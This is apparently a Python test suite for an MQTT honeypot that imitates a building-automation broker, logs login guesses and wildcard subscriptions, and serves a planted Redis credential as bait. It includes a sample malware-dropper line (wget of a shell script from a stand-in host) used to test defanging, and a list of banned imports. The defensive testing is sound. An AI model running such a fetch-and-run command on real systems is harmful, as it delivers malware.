"""The MQTT decoy (mqttpot.py): an open building-automation broker with invented topics. Packets are built by hand."""
from __future__ import annotations

import random
import unittest
from pathlib import Path

from uninvited import estate, mqttpot
from uninvited.core import Knock

ROOT = Path(__file__).resolve().parent.parent
SOURCE = (ROOT / "uninvited" / "mqttpot.py").read_text(encoding="utf-8")
NOW = 1_800_000_000.0
DL = "w" + "get ht" + "tp://dl.cdn-mirror.net/a.sh"


def s16(b: bytes) -> bytes:
    return len(b).to_bytes(2, "big") + b


def varint(n: int) -> bytes:
    out = bytearray()
    while True:
        d, n = n % 128, n // 128
        out.append(d | (128 if n else 0))
        if not n:
            return bytes(out)


def pkt(first: int, body: bytes) -> bytes:
    return bytes([first]) + varint(len(body)) + body


def connect(client="c1", user=None, pw=None, level=4, clean=True, will=None, keepalive=60, name=None, flags_extra=0):
    name = name or (b"MQTT" if level in (4, 5) else b"MQIsdp")
    flags = (2 if clean else 0) | (4 if will else 0) | (0x80 if user is not None else 0) | (0x40 if pw is not None else 0)
    body = s16(name) + bytes([level, flags | flags_extra]) + keepalive.to_bytes(2, "big")
    if level == 5:
        body += b"\x00"
    body += s16(client.encode())
    if will:
        body += (b"\x00" if level == 5 else b"") + s16(will[0].encode()) + s16(will[1])
    if user is not None:
        body += s16(user.encode())
    if pw is not None:
        body += s16(pw.encode())
    return pkt(0x10, body)


def subscribe(*filters, pid=1, qos=0, level=4):
    body = pid.to_bytes(2, "big") + (b"\x00" if level == 5 else b"") + b"".join(s16(f.encode()) + bytes([qos]) for f in filters)
    return pkt(0x82, body)


def publish(topic, payload=b"", qos=0, retain=False, pid=7, level=4):
    body = s16(topic.encode()) + (pid.to_bytes(2, "big") if qos else b"") + (b"\x00" if level == 5 else b"") + payload
    return pkt(0x30 | (qos << 1) | int(retain), body)


def split(out: bytes):
    """[(first byte, body)] from a stream of packets."""
    packets, i = [], 0
    while i < len(out):
        first, n, shift, i = out[i], 0, 0, i + 1
        while True:
            n |= (out[i] & 0x7F) << shift
            i += 1
            if not out[i - 1] & 0x80:
                break
            shift += 7
        packets.append((first, out[i:i + n]))
        i += n
    return packets


def fresh(**kw):
    return mqttpot.MqttSession("203.0.113.9", clock=lambda: NOW, **kw)


def joined(level=4, **kw):
    s = fresh(**kw)
    s.feed(connect(level=level))
    return s


def topics_of(out: bytes) -> list[str]:
    result = []
    for first, body in split(out):
        if first >> 4 == 3:
            n = int.from_bytes(body[:2], "big")
            result.append(body[2:2 + n].decode())
    return result


class SourceTests(unittest.TestCase):
    def test_the_module_cannot_reach_the_network_a_file_or_run_anything(self):
        for banned in ("import socket", "import subprocess", "import os", "urllib", "import requests", "import asyncio",
                       "import ssl", "os.system", "eval(", "exec(", "open(", "__import__", "pickle", "marshal"):
            self.assertNotIn(banned, SOURCE, banned)

    def test_no_em_dashes(self):
        self.assertNotIn("—", SOURCE)


class ConnectTests(unittest.TestCase):
    def test_the_three_protocol_levels_are_accepted(self):
        self.assertEqual(fresh().feed(connect(level=4)), b"\x20\x02\x00\x00")
        self.assertEqual(fresh().feed(connect(level=3)), b"\x20\x02\x00\x00")
        self.assertEqual(fresh().feed(connect(level=5)), b"\x20\x03\x00\x00\x00")

    def test_an_unsupported_protocol_is_refused(self):
        s = fresh()
        self.assertEqual(s.feed(connect(level=2, name=b"MQIsdp")), b"\x20\x02\x00\x01")
        self.assertTrue(s.closed)
        s = fresh()
        s.feed(connect(name=b"HTTP"))
        self.assertTrue(s.closed)

    def test_the_first_packet_must_be_connect(self):
        s = fresh()
        self.assertEqual(s.feed(subscribe("#")), b"")
        self.assertTrue(s.closed)

    def test_a_second_connect_ends_the_session(self):
        s = joined()
        s.feed(connect())
        self.assertTrue(s.closed)

    def test_the_reserved_flag_must_be_clear(self):
        s = fresh()
        self.assertEqual(s.feed(connect(flags_extra=1)), b"")
        self.assertTrue(s.closed)

    def test_an_empty_client_id_needs_a_clean_session(self):
        self.assertEqual(fresh().feed(connect(client="", clean=False)), b"\x20\x02\x00\x02")
        self.assertEqual(fresh().feed(connect(client="", clean=True)), b"\x20\x02\x00\x00")

    def test_the_open_broker_accepts_any_login_and_keeps_it(self):
        s = fresh()
        self.assertEqual(s.feed(connect(user="admin", pw="admin123")), b"\x20\x02\x00\x00")
        rec = s.record()
        self.assertEqual((rec["username"], rec["password"]), ("admin", "admin123"))
        self.assertEqual(rec["exploit"], "MQTT Credential Attempt")
        self.assertEqual(rec["detail"]["purpose"], "credential guessing")

    def test_a_closed_broker_refuses_everyone(self):
        s = fresh(auth="closed")
        self.assertEqual(s.feed(connect()), b"\x20\x02\x00\x05")
        self.assertTrue(s.closed)
        s = fresh(auth="closed")
        self.assertEqual(s.feed(connect(user="a", pw="b")), b"\x20\x02\x00\x04")
        s = fresh(auth="closed")
        self.assertEqual(s.feed(connect(level=5, user="a", pw="b")), b"\x20\x03\x00\x86\x00")
        s = fresh(auth="closed")
        self.assertEqual(s.feed(connect(level=5)), b"\x20\x03\x00\x87\x00")

    def test_a_credentials_broker_accepts_only_its_users(self):
        users = {"sensor": "s3cr3t"}
        self.assertEqual(fresh(auth="creds", users=users).feed(connect(user="sensor", pw="s3cr3t")), b"\x20\x02\x00\x00")
        self.assertEqual(fresh(auth="creds", users=users).feed(connect(user="sensor", pw="nope")), b"\x20\x02\x00\x04")
        self.assertEqual(fresh(auth="creds", users=users).feed(connect()), b"\x20\x02\x00\x05")

    def test_a_refused_login_is_still_recorded(self):
        s = fresh(auth="closed")
        s.feed(connect(user="root", pw="toor"))
        rec = s.record()
        self.assertEqual((rec["username"], rec["password"]), ("root", "toor"))
        self.assertFalse(rec["detail"]["accepted"])

    def test_the_will_and_the_client_id_are_recorded(self):
        s = fresh()
        s.feed(connect(client="mqtt-explorer-1a2b", will=("status/x", b"gone"), keepalive=30))
        rec = s.record()
        self.assertEqual(rec["detail"]["client_id"], "mqtt-explorer-1a2b")
        self.assertEqual(rec["detail"]["will"]["topic"], "status/x")
        self.assertEqual(rec["detail"]["keepalive"], 30)
        self.assertIn(("client id", "mqtt-explorer-1a2b"), rec["lines"])

    def test_a_bare_connect_is_a_scan(self):
        s = joined()
        self.assertTrue(s.record()["detail"]["scan"])
        self.assertIsNone(s.record()["exploit"])


class SubscribeTests(unittest.TestCase):
    def test_a_wildcard_gets_a_suback_and_the_retained_topics_but_not_sys(self):
        s = joined()
        out = s.feed(subscribe("#"))
        packets = split(out)
        self.assertEqual(packets[0], (0x90, b"\x00\x01\x00"))
        names = topics_of(out)
        self.assertIn("orrinvale/coldroom/1/temperature", names)
        self.assertFalse([n for n in names if n.startswith("$")])
        self.assertTrue(all(first == 0x31 for first, _ in packets[1:]))            # QoS 0, retain flag set

    def test_sys_topics_need_an_explicit_filter(self):
        out = joined().feed(subscribe("$SYS/#"))
        names = topics_of(out)
        self.assertIn("$SYS/broker/version", names)
        self.assertTrue(all(n.startswith("$SYS") for n in names))
        body = next(b for first, b in split(out) if first >> 4 == 3 and b"version" in b)
        self.assertTrue(body.endswith(b"mosquitto version 2.0.15"))

    def test_single_level_wildcards(self):
        out = joined().feed(subscribe("orrinvale/coldroom/+/temperature"))
        self.assertEqual(topics_of(out), ["orrinvale/coldroom/1/temperature"])

    def test_an_invalid_filter_is_refused_in_the_suback(self):
        out = joined().feed(subscribe("a/#/b", "ok/topic", pid=5))
        self.assertEqual(split(out)[0], (0x90, b"\x00\x05\x80\x00"))

    def test_qos_is_granted_up_to_one(self):
        out = joined().feed(subscribe("a", qos=2))
        self.assertEqual(split(out)[0][1][-1], 1)

    def test_a_wildcard_subscription_is_named_and_the_filters_kept(self):
        s = joined()
        s.feed(subscribe("#", "$SYS/#"))
        rec = s.record()
        self.assertEqual(rec["exploit"], "MQTT Wildcard Subscribe")
        self.assertEqual(rec["detail"]["subscriptions"], ["#", "$SYS/#"])
        self.assertEqual(rec["detail"]["purpose"], "reconnaissance")
        self.assertIn(("subscribe", "#, $SYS/#"), rec["lines"])

    def test_a_scoped_subscription_is_recorded_but_not_a_wildcard_sweep(self):
        s = joined()
        s.feed(subscribe("orrinvale/doors/dock-1/state"))
        self.assertIsNone(s.record()["exploit"])
        self.assertEqual(len(s.record()["detail"]["subscriptions"]), 1)

    def test_the_catalog_is_stable_within_an_hour_and_the_same_for_everyone(self):
        self.assertEqual(mqttpot.catalog(NOW), mqttpot.catalog(NOW + 60))
        a = dict(mqttpot.catalog(NOW))
        b = dict(mqttpot.catalog(NOW + 3 * 3600))
        self.assertEqual(set(a), set(b))
        self.assertTrue(any(a[k] != b[k] for k in a), "something should move with the hour")

    def test_v5_clients_get_property_bytes(self):
        s = joined(level=5)
        out = s.feed(subscribe("orrinvale/coldroom/1/door", level=5))
        suback, message = split(out)
        self.assertEqual(suback, (0x90, b"\x00\x01\x00\x00"))
        name = b"orrinvale/coldroom/1/door"
        self.assertEqual(message[1][:2 + len(name) + 1], len(name).to_bytes(2, "big") + name + b"\x00")

    def test_unsubscribe_ping_and_disconnect(self):
        s = joined()
        self.assertEqual(s.feed(pkt(0xA2, b"\x00\x09" + s16(b"a/b"))), b"\xb0\x02\x00\x09")
        self.assertEqual(s.feed(b"\xc0\x00"), b"\xd0\x00")
        self.assertEqual(s.feed(b"\xe0\x00"), b"")
        self.assertTrue(s.closed)
        self.assertEqual(s.record()["detail"]["pings"], 1)

    def test_what_is_sent_is_capped(self):
        s = joined()
        total = 0
        for _ in range(30):
            total += len(s.feed(subscribe("#", "$SYS/#")))
        self.assertLessEqual(s.sent_messages, 64)
        self.assertLessEqual(total, mqttpot.MAX_SENT + 30 * 40)


class BaitTests(unittest.TestCase):
    def test_the_gateway_config_carries_the_planted_cache_login(self):
        s = joined()
        out = s.feed(subscribe("orrinvale/ops/#"))
        text = b"".join(b for first, b in split(out) if first >> 4 == 3).decode()
        _, pw = estate.credential("redis")
        self.assertIn(f"redis://default:{pw}@10.20.4.34:6379/2", text)
        self.assertTrue(s.record()["detail"]["bait_served"])
        self.assertIn(("served", "a gateway config with a planted login"), s.record()["lines"])

    def test_it_is_only_served_to_a_filter_that_matches_it(self):
        s = joined()
        s.feed(subscribe("orrinvale/coldroom/#"))
        self.assertFalse(s.record()["detail"]["bait_served"])

    def test_the_bait_can_be_switched_off(self):
        s = joined(bait=False)
        out = s.feed(subscribe("#"))
        self.assertNotIn("orrinvale/ops/gateway/config", topics_of(out))
        self.assertFalse(s.record()["detail"]["bait_served"])

    def test_the_planted_login_is_one_the_honey_check_knows(self):
        from uninvited import honeytrap          # imported here: it pulls in every shell module
        out = joined().feed(subscribe("orrinvale/ops/#"))
        text = b"".join(b for first, b in split(out) if first >> 4 == 3).decode()
        self.assertEqual(honeytrap.label(text, limit=400, accounts=False), "cache Redis password")


class PublishTests(unittest.TestCase):
    def test_acknowledgements_by_qos(self):
        s = joined()
        self.assertEqual(s.feed(publish("a/b", b"x", qos=0)), b"")
        self.assertEqual(s.feed(publish("a/b", b"x", qos=1, pid=7)), b"\x40\x02\x00\x07")
        self.assertEqual(s.feed(publish("a/b", b"x", qos=2, pid=8)), b"\x50\x02\x00\x08")
        self.assertEqual(s.feed(pkt(0x62, b"\x00\x08")), b"\x70\x02\x00\x08")

    def test_a_publish_is_recorded_and_named(self):
        s = joined()
        s.feed(publish("orrinvale/doors/dock-1/set", b'{"state":"open"}', retain=True))
        rec = s.record()
        pub = rec["detail"]["publishes"][0]
        self.assertEqual((pub["topic"], pub["length"], pub["retain"]), ("orrinvale/doors/dock-1/set", 16, True))
        self.assertEqual(len(pub["sha"]), 12)
        self.assertEqual(rec["exploit"], "MQTT Publish Attempt")
        self.assertEqual(rec["detail"]["purpose"], "device control")
        self.assertIn("wrote to a device-control topic", rec["detail"]["notes"])

    def test_a_publish_to_a_status_topic_is_noted(self):
        s = joined()
        s.feed(publish("$SYS/broker/uptime", b"0"))
        self.assertIn("wrote to a broker status topic", s.record()["detail"]["notes"])

    def test_a_download_in_a_payload_is_defanged_and_named(self):
        s = joined()
        s.feed(publish("cmnd/tasmota/Backlog", DL.encode()))
        rec = s.record()
        self.assertEqual(rec["exploit"], "Malware Dropper Command")
        self.assertEqual(rec["detail"]["purpose"], "malware delivery")
        self.assertEqual(rec["detail"]["fetch"][0]["url"], "hxxp://dl[.]cdn-mirror[.]net/a[.]sh")
        self.assertEqual(rec["droppers"][0].host, "dl.cdn-mirror.net")
        self.assertNotIn("http://dl.cdn-mirror.net", repr(rec["detail"]))

    def test_a_publish_reaches_nobody_and_nothing_comes_back(self):
        s = joined()
        s.feed(subscribe("a/b"))
        self.assertEqual(s.feed(publish("a/b", b"hi")), b"")

    def test_the_preview_is_printable_and_cut(self):
        s = joined()
        head = b"a\x00b\x1b[31m"
        s.feed(publish("t", head + b"z" * 1000))
        pub = s.record()["detail"]["publishes"][0]
        self.assertTrue(pub["preview"].isprintable())
        self.assertLessEqual(len(pub["preview"]), 240)
        self.assertEqual(pub["length"], len(head) + 1000)

    def test_publishes_recorded_are_capped_but_counted(self):
        s = joined()
        for i in range(30):
            s.feed(publish(f"t/{i}", b"x"))
        rec = s.record()
        self.assertEqual(len(rec["detail"]["publishes"]), mqttpot.MAX_PUBLISHES)
        self.assertEqual(rec["detail"]["publish_count"], 30)

    def test_v5_publish_with_properties(self):
        s = joined(level=5)
        self.assertEqual(s.feed(publish("a/b", b"x", qos=1, pid=9, level=5)), b"\x40\x02\x00\x09")
        self.assertEqual(s.record()["detail"]["publishes"][0]["length"], 1)


class RecordTests(unittest.TestCase):
    def test_the_record_fits_a_knock(self):
        s = joined()
        s.feed(subscribe("#"))
        rec = s.record()
        k = Knock(proto="MQTT", ip="203.0.113.9", port=1883, username=rec["username"], password=rec["password"],
                  lines=rec["lines"], detail=rec["detail"])
        self.assertEqual(k.proto, "MQTT")
        self.assertEqual(set(rec), {"exploit", "purpose", "lines", "detail", "username", "password", "honey", "raw", "droppers"})
        for key, value in rec["lines"]:
            self.assertIsInstance(key, str)
            self.assertIsInstance(value, str)
            self.assertTrue(value.isprintable())

    def test_the_strongest_name_wins(self):
        s = joined()
        s2 = fresh()
        s2.feed(connect(user="u", pw="p"))
        s2.feed(subscribe("#"))
        s2.feed(publish("t", b"x"))
        self.assertEqual(s2.record()["exploit"], "MQTT Publish Attempt")
        self.assertIsNone(s.record()["exploit"])


class HostileTests(unittest.TestCase):
    def test_a_conversation_split_into_single_bytes_gets_the_same_answers(self):
        script = (connect(user="a", pw="b") + subscribe("#", "$SYS/#") + publish("t", b"x", qos=1) + b"\xc0\x00"
                  + pkt(0xA2, b"\x00\x02" + s16(b"t")))
        whole = fresh().feed(script)
        s = fresh()
        out = b"".join(s.feed(script[i:i + 1]) for i in range(len(script)))
        self.assertEqual(out, whole)

    def test_a_malformed_remaining_length_ends_the_session(self):
        s = fresh()
        self.assertEqual(s.feed(b"\x10\xff\xff\xff\xff\xff"), b"")
        self.assertTrue(s.closed)

    def test_an_oversized_packet_is_refused_without_buffering_it(self):
        s = fresh()
        s.feed(b"\x10" + varint(10_000_000) + b"A" * 50)
        self.assertTrue(s.closed)

    def test_http_and_tls_on_the_port_end_the_session(self):
        for junk in (b"GET / HTTP/1.1\r\n\r\n", b"\x16\x03\x01\x02\x00\x01\x00\x01\xfc\x03\x03"):
            s = fresh()
            s.feed(junk)
            self.assertTrue(s.closed)
            self.assertEqual(s.errors, 0)

    def test_truncated_fields_never_raise(self):
        for cut in range(1, len(connect(user="a", pw="b", will=("w", b"x")))):
            s = fresh()
            s.feed(connect(user="a", pw="b", will=("w", b"x"))[:cut])
            s.record()
            self.assertEqual(s.errors, 0)

    def test_lying_lengths_inside_a_packet_never_raise(self):
        bad = [pkt(0x10, s16(b"MQTT") + b"\x04\x02\x00\x3c" + b"\xff\xff"),
               pkt(0x10, s16(b"MQTT") + b"\x04\xc2\x00\x3c" + s16(b"id") + b"\x00\x09ab"),
               pkt(0x10, s16(b"MQTT") + b"\x05\x02\x00\x3c" + b"\xff\xff\xff\xff\x7f"),
               pkt(0x10, s16(b"MQTT") + b"\x04\x06\x00\x3c" + s16(b"id") + b"\x00\x05ab")]
        for data in bad:
            s = fresh()
            s.feed(data)
            s.record()
            self.assertEqual(s.errors, 0)
        for body in (b"", b"\x00", b"\x00\x01", b"\x00\x01\x00\xff\xffa", b"\x00\x01" + b"\x00\x00" * 4):
            s = joined()
            s.feed(pkt(0x82, body))
            s.feed(pkt(0xA2, body))
            s.feed(pkt(0x32, body))
            self.assertEqual(s.errors, 0)

    def test_random_bytes_never_raise_or_error(self):
        rng = random.Random(13)
        for _ in range(500):
            s = fresh()
            s.feed(bytes(rng.randrange(256) for _ in range(rng.randint(0, 200))))
            s.record()
            self.assertEqual(s.errors, 0)

    def test_mutated_conversations_never_raise_or_error(self):
        rng = random.Random(31)
        script = bytearray(connect(user="a", pw="b", will=("w", b"x")) + subscribe("#", "a/+/b") + publish("t", DL.encode(), qos=2)
                           + pkt(0xA2, b"\x00\x02" + s16(b"t")) + b"\xc0\x00" + connect(level=5) + subscribe("x", level=5))
        for _ in range(1500):
            data = bytearray(script)
            for _ in range(rng.randint(1, 6)):
                data[rng.randrange(len(data))] = rng.randrange(256)
            s = fresh()
            s.feed(bytes(data[:rng.randrange(len(data)) if rng.random() < 0.3 else len(data)]))
            rec = s.record()
            self.assertEqual(s.errors, 0, bytes(data).hex())
            self.assertIn("lines", rec)

    def test_filters_and_packets_are_capped(self):
        s = joined()
        s.feed(subscribe(*[f"f/{i}" for i in range(60)]))
        self.assertLessEqual(len(s.record()["detail"]["subscriptions"]), mqttpot.MAX_FILTERS)
        for _ in range(mqttpot.MAX_PACKETS + 20):
            s.feed(b"\xc0\x00")
        self.assertTrue(s.closed)

    def test_a_flood_of_bytes_ends_the_session(self):
        s = joined()
        for _ in range(40):
            s.feed(publish("t", b"A" * 20000))
        self.assertTrue(s.closed)

    def test_a_closed_session_answers_nothing(self):
        s = fresh()
        s.feed(b"junk junk junk junk")
        self.assertEqual(s.feed(connect()), b"")

    def test_unknown_packet_types_end_the_session(self):
        s = joined()
        s.feed(b"\x00\x00")
        self.assertTrue(s.closed)


class FilterTests(unittest.TestCase):
    def test_validity(self):
        for good in ("#", "+", "a/b", "a/+/b", "a/#", "+/+", "$SYS/#"):
            self.assertTrue(mqttpot.valid_filter(good), good)
        for bad in ("", "a/#/b", "a#", "a+/b", "#/a", "a\x00b", "x" * 300):
            self.assertFalse(mqttpot.valid_filter(bad), bad)

    def test_matching(self):
        cases = [("#", "a/b", True), ("a/#", "a", True), ("a/+", "a/b", True), ("a/+", "a/b/c", False), ("+/b", "a/b", True),
                 ("a/b", "a/b", True), ("a/b", "a/c", False), ("#", "$SYS/x", False), ("+/x", "$SYS/x", False),
                 ("$SYS/#", "$SYS/x/y", True), ("a/b/c", "a/b", False)]
        for f, t, want in cases:
            self.assertEqual(mqttpot.matches(f, t), want, (f, t))


if __name__ == "__main__":
    unittest.main()
